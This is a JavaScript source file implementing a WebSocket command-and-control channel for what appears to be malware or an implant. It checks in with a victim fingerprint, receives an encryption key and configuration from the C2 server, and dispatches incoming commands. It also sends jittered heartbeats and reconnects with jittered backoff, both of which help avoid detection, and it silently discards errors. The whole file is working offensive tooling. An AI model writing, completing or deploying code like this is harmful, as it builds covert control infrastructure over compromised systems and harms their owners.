/**
 * websocket.js - WebSocket C2 channel with auto-reconnect,
 * jittered heartbeat, offline queue, and AES-256-GCM encryption.
 */

class WSChannel extends Channel {
  constructor(c2Url, fingerprint, opts = {}) {
    super(opts);
    this._c2Url = c2Url;
    this._fingerprint = fingerprint;
    this._ws = null;
    this._reconnectDelay = 1000;
    this._maxReconnectDelay = 60000;
    this._reconnectTimer = null;
    this._heartbeatId = null;
    this._intentionalClose = false;
    this._handshakeComplete = false;
    this._binaryMode = opts.binaryMode || false;
    if (opts.sessionId) this._sessionId = opts.sessionId;
    if (opts.resumeToken) this._resumeToken = opts.resumeToken;
  }

  async connect() {
    this._intentionalClose = false;
    return this._doConnect();
  }

  _doConnect() {
    return new Promise((resolve, reject) => {
      try {
        this._ws = new WebSocket(this._c2Url);
        this._ws.binaryType = 'arraybuffer';

        this._ws.onopen = () => {
          this._reconnectDelay = 1000;
          this._sendCheckin();
          resolve();
        };

        this._ws.onmessage = async (event) => {
          try {
            await this._handleMessage(event.data);
          } catch (_) {}
        };

        this._ws.onclose = () => {
          this._connected = false;
          this._handshakeComplete = false;
          this._stopHeartbeat();
          if (!this._intentionalClose) {
            this._scheduleReconnect();
          }
        };

        this._ws.onerror = () => {
          if (!this._connected) reject(new Error('WebSocket connection failed'));
        };
      } catch (e) {
        reject(e);
      }
    });
  }

  _sendCheckin() {
    var msg = {
      type: 'checkin',
      data: { fingerprint: this._fingerprint }
    };
    if (this._sessionId) {
      msg.session_id = this._sessionId;
    }
    if (this._resumeToken) {
      msg.resume_token = this._resumeToken;
    }
    this._ws.send(JSON.stringify(msg));
  }

  async _handleMessage(raw) {
    if (!this._handshakeComplete) {
      const msg = JSON.parse(typeof raw === 'string' ? raw : new TextDecoder().decode(raw));
      if (msg.type === 'config' && msg.key) {
        const keyBytes = Uint8Array.from(atob(msg.key), c => c.charCodeAt(0));
        await this._importKey(keyBytes);
        this._sessionId = msg.sid || null;
        this._resumeToken = msg.resume_token || null;
        this._handshakeComplete = true;
        this._connected = true;
        this._startHeartbeat();
        this._flushQueue();
        if (msg.config) this._dispatch({ type: 'config', data: msg.config });
        return;
      }
    }

    const parsed = await this._parsePayload(raw);
    this._dispatch(parsed);
  }

  async _transmit(payload) {
    if (!this._ws || this._ws.readyState !== WebSocket.OPEN) {
      throw new Error('WebSocket not open');
    }
    try {
      this._ws.send(payload);
    } catch (e) {
      this._connected = false;
      throw e;
    }
  }

  _startHeartbeat() {
    this._stopHeartbeat();
    if (typeof Jitter !== 'undefined' && Jitter.jitteredInterval) {
      this._heartbeatId = Jitter.jitteredInterval(() => {
        this._sendHeartbeat();
      }, 30000, 120000);
    } else {
      const tick = () => {
        if (!this._connected) return;
        this._sendHeartbeat();
        const delay = 30000 + Math.floor(Math.random() * 90000);
        this._heartbeatId = setTimeout(tick, delay);
      };
      const initial = 30000 + Math.floor(Math.random() * 90000);
      this._heartbeatId = setTimeout(tick, initial);
    }
  }

  async _sendHeartbeat() {
    try {
      await this.send({
        type: 'heartbeat',
        sid: this._sessionId,
        data: { ts: Date.now() }
      });
    } catch (_) {}
  }

  _stopHeartbeat() {
    if (this._heartbeatId !== null) {
      if (typeof Jitter !== 'undefined' && Jitter.clearJitteredInterval) {
        Jitter.clearJitteredInterval(this._heartbeatId);
      } else {
        clearTimeout(this._heartbeatId);
      }
      this._heartbeatId = null;
    }
  }

  _scheduleReconnect() {
    if (this._reconnectTimer) clearTimeout(this._reconnectTimer);
    const jitter = Math.floor(Math.random() * this._reconnectDelay * 0.3);
    const delay = this._reconnectDelay + jitter;
    this._reconnectTimer = setTimeout(() => {
      this._reconnectDelay = Math.min(this._reconnectDelay * 2, this._maxReconnectDelay);
      this._doConnect().catch(() => {});
    }, delay);
  }

  disconnect() {
    this._intentionalClose = true;
    this._stopHeartbeat();
    if (this._reconnectTimer) {
      clearTimeout(this._reconnectTimer);
      this._reconnectTimer = null;
    }
    if (this._ws) {
      this._ws.close();
      this._ws = null;
    }
    super.disconnect();
    this._handshakeComplete = false;
  }

  clearSensitiveData() {
    this._encKey = null;
    this._sessionId = null;
    this._resumeToken = null;
    this._queue.length = 0;
    this._handshakeComplete = false;
  }
}

if (typeof module !== 'undefined' && module.exports) {
  module.exports = WSChannel;
}
